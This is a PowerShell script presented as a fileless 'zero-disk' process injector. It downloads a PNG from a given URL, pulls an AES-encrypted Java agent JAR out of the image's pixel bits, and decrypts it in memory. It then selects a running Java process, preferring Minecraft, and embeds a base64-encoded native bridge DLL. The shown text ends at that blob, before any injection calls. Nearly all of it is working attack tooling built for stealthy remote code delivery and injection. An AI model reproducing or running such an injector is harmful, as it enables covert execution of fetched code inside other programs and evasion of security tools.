#requires -Version 5.1
<#
  Inject-Pure.ps1 - the whole zero-disk injector in PowerShell.

  No exe, no Add-Type, no temp files. P/Invoke stubs are built in memory with
  System.Reflection.Emit (DefinePInvokeMethod + PreserveSig), the bridge PE is
  mapped with VirtualAllocEx/WriteProcessMemory, and the agent jar is read out
  of the PNG's RGB LSBs and decrypted in memory.

  Usage:
    .\Inject-Pure.ps1 -Url https://host/x.png
    .\Inject-Pure.ps1 -Url .\build\payload.png -TargetPid 1234

  Blobs default to ..\build (bridge.dll + classes). Pass -Bridge/-Shim/-MemJar
  to override.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$Url,

    [Alias('Pid')]
    [int]$TargetPid = 0,

    [string]$Bridge = '',
    [string]$Shim = '',
    [string]$MemJar = '',

    [string]$Options = 'nofile=1;fileless=1',
    [int]$TimeoutSec = 120,
    [switch]$DryRun
)

$ErrorActionPreference = 'Stop'
if ([IntPtr]::Size -ne 8) { throw "64-bit PowerShell required" }

$here = $PSScriptRoot
if (-not $Bridge -and $here) { $Bridge = Join-Path $here '..\build\bridge.dll' }
if (-not $Shim   -and $here) { $Shim   = Join-Path $here '..\build\classes\fileless\JvmtiInstrumentation.class' }
if (-not $MemJar -and $here) { $MemJar = Join-Path $here '..\build\classes\fileless\MemJar.class' }

# ---------------------------------------------------------------------------
# in-memory P/Invoke
# ---------------------------------------------------------------------------
function New-NativeApi {
    $an = New-Object System.Reflection.AssemblyName('fl.native')
    $ab = [System.Reflection.Emit.AssemblyBuilder]::DefineDynamicAssembly(
        $an, [System.Reflection.Emit.AssemblyBuilderAccess]::Run)
    $mb = $ab.DefineDynamicModule('fl.native')
    $tb = $mb.DefineType('FlNative',
        [System.Reflection.TypeAttributes]::Public -bor
        [System.Reflection.TypeAttributes]::Abstract -bor
        [System.Reflection.TypeAttributes]::Sealed)

    $attrs = [System.Reflection.MethodAttributes]::Public -bor
             [System.Reflection.MethodAttributes]::Static -bor
             [System.Reflection.MethodAttributes]::PinvokeImpl
    $cc = [System.Reflection.CallingConventions]::Standard
    $wc = [System.Runtime.InteropServices.CallingConvention]::Winapi
    $ansi = [System.Runtime.InteropServices.CharSet]::Ansi

    $defs = @(
        @('GetModuleHandleA', 'kernel32.dll', [IntPtr], @([string])),
        @('LoadLibraryA',     'kernel32.dll', [IntPtr], @([string])),
        @('GetProcAddress',   'kernel32.dll', [IntPtr], @([IntPtr], [string])),
        @('GetProcAddressOrdinal', 'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr])),
        @('OpenProcess',      'kernel32.dll', [IntPtr], @([uint32], [bool], [uint32])),
        @('VirtualAllocEx',   'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr], [uint64], [uint32], [uint32])),
        @('VirtualFreeEx',    'kernel32.dll', [bool],   @([IntPtr], [IntPtr], [uint64], [uint32])),
        @('WriteProcessMemory', 'kernel32.dll', [bool], @([IntPtr], [IntPtr], [IntPtr], [uint64], [IntPtr])),
        @('ReadProcessMemory',  'kernel32.dll', [bool], @([IntPtr], [IntPtr], [IntPtr], [uint64], [IntPtr])),
        @('VirtualProtectEx', 'kernel32.dll', [bool],   @([IntPtr], [IntPtr], [uint64], [uint32], [IntPtr])),
        @('CreateRemoteThread', 'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr], [uint64], [IntPtr], [IntPtr], [uint32], [IntPtr])),
        @('WaitForSingleObject', 'kernel32.dll', [uint32], @([IntPtr], [uint32])),
        @('CloseHandle',      'kernel32.dll', [bool],   @([IntPtr])),
        @('GetLastError',     'kernel32.dll', [uint32], @())
    )

    foreach ($d in $defs) {
        $name = $d[0]
        $entry = $name
        if ($name -eq 'GetProcAddressOrdinal') { $entry = 'GetProcAddress' }
        $m = $tb.DefinePInvokeMethod($name, $d[1], $entry, $attrs, $cc, $d[2], [Type[]]$d[3], $wc, $ansi)
        # Without PreserveSig the runtime emits a managed stub that returns
        # default values instead of calling the export.
        $m.SetImplementationFlags([System.Reflection.MethodImplAttributes]::PreserveSig)
    }

    return $tb.CreateType()
}

$script:nat = New-NativeApi
$script:methods = @{}
function N([string]$name, [object[]]$a) {
    if (-not $script:methods.ContainsKey($name)) {
        $script:methods[$name] = $script:nat.GetMethod($name)
    }
    return $script:methods[$name].Invoke($null, $a)
}
function LastError { return [uint32](N 'GetLastError' @()) }

# ---------------------------------------------------------------------------
# fetch + stego decode (same format as PngStego.java)
# ---------------------------------------------------------------------------
Add-Type -AssemblyName System.Drawing
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$key = [byte[]](0..31)

if ($Url -match '^https?://') {
    $png = (New-Object Net.WebClient).DownloadData($Url)
} else {
    $png = [IO.File]::ReadAllBytes((Resolve-Path $Url).Path)
}
if (-not $png -or $png.Length -lt 64) { throw "empty PNG" }

$ms = New-Object IO.MemoryStream(, $png)
$bmp = [Drawing.Bitmap]::FromStream($ms)
$w = $bmp.Width; $h = $bmp.Height
$rect = New-Object Drawing.Rectangle 0, 0, $w, $h
$lock = $bmp.LockBits($rect, [Drawing.Imaging.ImageLockMode]::ReadOnly,
                      [Drawing.Imaging.PixelFormat]::Format32bppArgb)
$stride = [Math]::Abs($lock.Stride)
$pixels = New-Object byte[] ($stride * $h)
[Runtime.InteropServices.Marshal]::Copy($lock.Scan0, $pixels, 0, $pixels.Length)
$bmp.UnlockBits($lock); $bmp.Dispose(); $ms.Dispose()

if (($w * $h * 3) -lt (25 + 32) * 8) { throw "image too small" }

$script:bit = 0
function Read-Bits([int]$count) {
    $out = New-Object byte[] $count
    $bit = $script:bit
    $total = $count * 8
    $oi = 0; $v = 0; $n = 0
    $pixelIdx = [int][Math]::Floor($bit / 3)
    $ch = $bit % 3
    $value = [BitConverter]::ToInt32($pixels, $pixelIdx * 4)
    for ($i = 0; $i -lt $total; $i++) {
        $v = ($v -shl 1) -bor (($value -shr (16 - ($ch * 8))) -band 1)
        $ch++
        if ($ch -eq 3) {
            $ch = 0
            $pixelIdx++
            if ($i + 1 -lt $total) {
                $value = [BitConverter]::ToInt32($pixels, $pixelIdx * 4)
            }
        }
        $bit++
        $n++
        if ($n -eq 8) { $out[$oi] = [byte]$v; $oi++; $v = 0; $n = 0 }
    }
    $script:bit = $bit
    return , $out
}

$header = Read-Bits 25
if ($header[0] -ne 0x4A -or $header[1] -ne 0x41 -or $header[2] -ne 0x52 -or $header[3] -ne 0x32) {
    throw "no JAR2 payload"
}
if ($header[4] -ne 0x03) { throw "unsupported flags" }
$iv = [byte[]]$header[5..20]
$cipherLen = ([int]$header[21] -shl 24) -bor ([int]$header[22] -shl 16) -bor
             ([int]$header[23] -shl 8) -bor [int]$header[24]
if ($cipherLen -le 0 -or $cipherLen -gt 64MB) { throw "bad cipher length" }
if ((25 + $cipherLen + 32) * 8 -gt ($w * $h * 3)) { throw "payload exceeds image" }

$cipher = Read-Bits $cipherLen
$tag    = Read-Bits 32
$signed = New-Object byte[] (25 + $cipherLen)
[Array]::Copy($header, 0, $signed, 0, 25)
[Array]::Copy($cipher, 0, $signed, 25, $cipherLen)

$hmac = New-Object Security.Cryptography.HMACSHA256 -ArgumentList (, $key)
$calc = $hmac.ComputeHash($signed)
$diff = 0
for ($i = 0; $i -lt 32; $i++) { $diff = $diff -bor ($calc[$i] -bxor $tag[$i]) }
if ($diff -ne 0) { throw "HMAC mismatch" }

$aes = [Security.Cryptography.Aes]::Create()
$aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'; $aes.Key = $key; $aes.IV = $iv
$jar = $aes.CreateDecryptor().TransformFinalBlock($cipher, 0, $cipher.Length)
if (-not $jar -or $jar.Length -lt 22) { throw "decrypt produced no jar" }
Write-Host ("jar   {0} bytes (in memory)" -f $jar.Length)

if ($DryRun) {
    $sha = [Security.Cryptography.SHA256]::Create().ComputeHash($jar)
    Write-Host ("sha256 " + ([BitConverter]::ToString($sha).Replace('-', '').ToLowerInvariant()))
    $global:LASTEXITCODE = 0
    return
}

# ---------------------------------------------------------------------------
# target process
# ---------------------------------------------------------------------------
if ($TargetPid -le 0) {
    $proc = Get-Process -Name javaw, java -ErrorAction SilentlyContinue |
            Where-Object { $_.MainWindowTitle -match 'Minecraft' } |
            Select-Object -First 1
    if (-not $proc) {
        $proc = Get-Process -Name javaw, java -ErrorAction SilentlyContinue |
                Sort-Object WorkingSet64 -Descending | Select-Object -First 1
    }
    if (-not $proc) { throw "no java/javaw found; pass -TargetPid" }
    $TargetPid = $proc.Id
}
Write-Host "pid   $TargetPid"

$bridgeBytes = [Convert]::FromBase64String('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AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAsCgAAAAAAADCKAAAAAAAANAoAAAAAAAA4CgAAAAAAAD0KAAAAAAAAKAoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAOggAIABAAAA+CAAgAEAAAAAEACAAQAAACghAIABAAAAQCEAgAEAAADQEACAAQAAAHAhAIABAAAAiCEAgAEAAAAgEQCAAQAAAKAhAIABAAAAuCEAgAEAAADwEQCAAQAAANAhAIABAAAA6CEAgAEAAAAwEgCAAQAAAAAiAIABAAAAGCIAgAEAAABwEwCAAQAAAEgiAIABAAAAWCIAgAEAAABAFACAAQAAAG5BZGRUcmFuc2Zvcm1lcgAoTGphdmEvbGFuZy9pbnN0cnVtZW50L0NsYXNzRmlsZVRyYW5zZm9ybWVyO1opVgBuUmVtb3ZlVHJhbnNmb3JtZXIAAAAAAAAoTGphdmEvbGFuZy9pbnN0cnVtZW50L0NsYXNzRmlsZVRyYW5zZm9ybWVyOylaAABuR2V0QWxsTG9hZGVkQ2xhc3NlcwAAAAAoKVtMamF2YS9sYW5nL0NsYXNzOwAAAABuSXNNb2RpZmlhYmxlQ2xhc3MAAAAAAAAoTGphdmEvbGFuZy9DbGFzczspWgAAAABuUmV0cmFuc2Zvcm1DbGFzc2VzAAAAAAAoW0xqYXZhL2xhbmcvQ2xhc3M7KVYAAABuR2V0SW5pdGlhdGVkQ2xhc3NlcwAAAAAoTGphdmEvbGFuZy9DbGFzc0xvYWRlcjspW0xqYXZhL2xhbmcvQ2xhc3M7AAAAAABuR2V0T2JqZWN0U2l6ZQAAKExqYXZhL2xhbmcvT2JqZWN0OylKAAAAKExqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7TGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9DbGFzcztMamF2YS9zZWN1cml0eS9Qcm90ZWN0aW9uRG9tYWluO1tCKVtCAAAAAAAAAAB0cmFuc2Zvcm0AAAAAAAAAamF2YS9sYW5nL0NsYXNzAGphdmEvbGFuZy9pbnN0cnVtZW50L1VubW9kaWZpYWJsZUNsYXNzRXhjZXB0aW9uAGp2bXRpIFJldHJhbnNmb3JtQ2xhc3NlcyBmYWlsZWQAanZtLmRsbABKTklfR2V0Q3JlYXRlZEphdmFWTXMAAABmaWxlbGVzcy9NZW1KYXIAamF2YS9sYW5nL0NsYXNzTG9hZGVyAAAAKClMamF2YS9sYW5nL0NsYXNzTG9hZGVyOwAAAAAAAABnZXRQbGF0Zm9ybUNsYXNzTG9hZGVyAAAoW0JMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylWAAAAADxpbml0PgAAKExqYXZhL2xhbmcvU3RyaW5nO1pMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylMamF2YS9sYW5nL0NsYXNzOwAAAGZvck5hbWUAbm9kbGwubG9hZGVyLmltcGwuQWdlbnRJbXBsAAAAAABmaWxlbGVzcy9Kdm10aUluc3RydW1lbnRhdGlvbgAAACgpVgAAAAAAKExqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvaW5zdHJ1bWVudC9JbnN0cnVtZW50YXRpb247KUxqYXZhL2xhbmcvT2JqZWN0OwAAAABzdGFydAAAAExqYXZhL2xhbmcvU3RyaW5nOwAAAAAAAGxhc3RTdGF0dXMAAAAAAACAqBZrAAAAAA0AAAD8AAAAMCUAADAXAAAYAAAAAIAAgAAAAAAAAAAAAAAAAAAAAAAAAAAAABAAAFsNAAAudGV4dCRtbgAAAAAAIAAAQAAAAC5pZGF0YSQ1AAAAAEAgAADYBAAALnJkYXRhAAAYJQAAGAAAAC5yZGF0YSR2b2x0bWQAAAAwJQAA/AAAAC5yZGF0YSR6enpkYmcAAAAsJgAAxAEAAC54ZGF0YQAA8CcAAEwAAAAuZWRhdGEAADwoAAAUAAAALmlkYXRhJDIAAAAAUCgAABgAAAAuaWRhdGEkMwAAAABoKAAAOAAAAC5pZGF0YSQ0AAAAAKAoAAB0AAAALmlkYXRhJDYAAAAAADAAABkAAAAuYnNzAAAAAABAAAB0AQAALnBkYXRhAAABDgEADkIAAAEWBAAWkhLAEHAPMCEFAgAFZA8AABUAADUVAAA0JgAAIQwEAAzkCQAAZA8AABUAADUVAAA0JgAAIQoEAAr0CAAFVA4AYhUAALkVAABUJgAAIQAAAGIVAAC5FQAAVCYAACEAAAAAFQAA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')
